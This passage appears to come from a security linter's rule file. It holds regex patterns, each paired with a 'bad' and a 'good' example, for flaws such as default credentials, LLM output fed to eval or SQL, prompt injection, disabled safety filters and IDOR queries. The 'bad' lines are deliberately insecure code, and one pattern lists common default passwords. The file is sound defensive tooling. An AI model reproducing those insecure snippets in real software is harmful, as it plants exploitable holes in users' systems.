r rc \bstrtoi\s*\(\s*(?:input|req|request)\$
bad: n = strtol(s, NULL, 0);
good: n = strtol(s, NULL, 10);

@ default-credential lang=dockerfile
dockerfile re (?mi)^\s*ENV\s+\w*(?:PASSWORD|USER|SECRET|TOKEN)\w*[\s=]+["']?(?:admin|root|password|changeme|default|test|postgres|guest|1234|secret)["']?\s*$
yaml re (?mi)^\s*-?\s*\w*(?:password|user|secret|token)\w*\s*[:=]\s*["']?(?:admin|root|password|changeme|default|test|postgres|guest|1234|secret)["']?\s*$
r re \b(?:user|username|password|pwd)\s*=\s*["'](?:admin|root|password|changeme|default|postgres|guest|1234)["']
python re \b(?:user|username|password|pwd)\s*=\s*["'](?:admin|root|password|changeme|default|postgres|guest|1234)["']
bad: ENV POSTGRES_PASSWORD=postgres
good: ENV POSTGRES_PASSWORD_FILE=/run/secrets/pg

@ default-password
r re \bSys\.getenv\s*\(\s*["']\w*(?i:password|passwd|pwd)\w*["']\s*,\s*(?:unset\s*=\s*)?["'][^"']+["']
python re \bos\.(?:getenv|environ\.get)\s*\(\s*["']\w*(?i:password|passwd|pwd)\w*["']\s*,\s*["'][^"']+["']
javascript,typescript re \bprocess\.env\.\w*(?i:password|passwd|pwd)\w*\s*\|\|\s*["'][^"']+["']
bad: pw <- Sys.getenv("DB_PASSWORD", unset = "admin")
good: pw <- Sys.getenv("DB_PASSWORD"); if (!nzchar(pw)) stop("DB_PASSWORD is not set")

@ llm-output-to-sink
r rc \b(?:eval|system|system2|source|HTML|dbExecute|dbGetQuery)\s*\((?:[^()]|\([^()]*\))*?\b\w+\$chat\s*\(
r rc \beval\s*\(\s*parse\s*\(\s*text\s*=\s*\w+\$chat\s*\(
python rc \b(?:eval|exec|os\.system|subprocess\.\w+|cursor\.execute)\s*\([^)]*\.(?:choices\[0\]\.message\.content|content\[0\]\.text|completion)
javascript,typescript rc \b(?:eval|execSync|innerHTML\s*=)[^;\n]*\.(?:choices\[0\]\.message\.content|content\[0\]\.text)
bad: eval(parse(text = chat$chat(q)))
good: ans <- chat$chat(q); stopifnot(ans %in% c("yes", "no"))

@ llm-prompt-injection precision=low
r rc \bchat\w*\s*\([^)]*\bsystem_prompt\s*=\s*(?:paste0?|glue::glue|glue|sprintf)\s*\([^)]*(?:input|req|request)\$
python rc ["']role["']\s*:\s*["']\s*system\s*["']\s*,\s*["']content["']\s*:\s*(?:f["']|[^,}]*\+)[^}]*request\.
bad: chat(system_prompt = paste("Summarise:", req$body$text))
good: chat(system_prompt = "Summarise the user's text.", req$body$text)

@ llm-insecure-inference-params precision=low
r rc \btemperature\s*=\s*(?:1\.[6-9]|[2-9])(?:\.\d+)?\b
python rc \btemperature\s*=\s*(?:1\.[6-9]|[2-9])(?:\.\d+)?\b
python re ["']?(?:threshold|category)["']?\s*[:=]\s*["']BLOCK_NONE["']
bad: chat_openai(params = params(temperature = 2))
good: chat_openai(params = params(temperature = 0.2))

@ shared-auth-token precision=low
r rc (?s)^\s*(\w+)\s*<-\s*(?:openssl::rand_bytes|sodium::random)\s*\([^)]*\).*?\b\w*(?i:login|auth)\w*\s*<-\s*function\s*\([^)]*\)[^\n]*\b\1\b
bad: TOKEN <- openssl::rand_bytes(32); login <- function(u,p) if (ok(u,p)) TOKEN
good: login <- function(u,p) if (ok(u,p)) openssl::rand_bytes(32)

@ parser-differential precision=low
r re \bif\s*\(\s*grepl\s*\(\s*["']\^https?://[^"']*["']\s*,\s*(\w+)\s*\)\s*\)\s*(?:httr::)?(?:GET|POST)\s*\(\s*\1\b
python re \bif\s+re\.match\s*\(\s*r?["']\^https?://[^"']*["']\s*,\s*(\w+)\s*\)\s*:\s*\n?\s*requests\.\w+\s*\(\s*\1\b
bad: if (grepl("^https://ok\\.org", u)) httr::GET(u)
good: if (identical(curl::curl_parse_url(u)$host, "ok.org")) httr::GET(u)

@ cache-no-expiry precision=low
r rc \bmemoise(?:::memoise)?\s*\(\s*\w*(?i:token|fetch|auth|get)\w*\s*\)
r rc \bcachem::cache_(?:mem|disk)\s*\((?![^)]*max_age)[^)]*\)
python rc @(?:functools\.)?lru_cache\b[^\n]*\n\s*def\s+\w*(?i:token|fetch|auth)\w*
bad: get_token <- memoise::memoise(fetch_token)
good: get_token <- memoise::memoise(fetch_token, cache = cachem::cache_mem(max_age = 300))

@ state-change-without-restore
r rc (?m)^\s*options\s*\(\s*\w+\s*=[^\n]*\)\s*;?\s*\n?\s*\w+\s*\( !! on\.exit|withr::|old\s*<-
r rc (?m)^\s*(?:par|Sys\.setlocale|Sys\.setenv)\s*\([^\n]*\)\s*;?\s*$ !! on\.exit|withr::
bad: options(warn = 2); run()
good: old <- options(warn = 2); on.exit(options(old)); run()

@ sql-pk-idor precision=low
r re \bdbGetQuery\s*\([^\n]*WHERE\s+id\s*=\s*\?["'][^\n]*params\s*=\s*list\s*\(\s*(?:input|req|request)\$ !! (?i:owner|tenant|user_?id)
bad: dbGetQuery(con, "SELECT * FROM acct WHERE id = ?", params = list(input$acct))
good: dbGetQuery(con, "SELECT * FROM acct WHERE id = ? AND owner = ?", params = list(input$acct, session$user))

@ windows-device-name cwe=CWE-67 lang=r precision=low
r rc \b(?:writeLines|readLines|file|saveRDS|readRDS|write\.csv|read\.csv|file\.create|file\.copy)\s*\([^\n]*\bbasename\s*\(\s*(?:input|req|request)\$
bad: writeLines(x, file.path(out, basename(input$f)))
good: writeLines(x, file.path(out, fs::path_sanitize(input$f)))
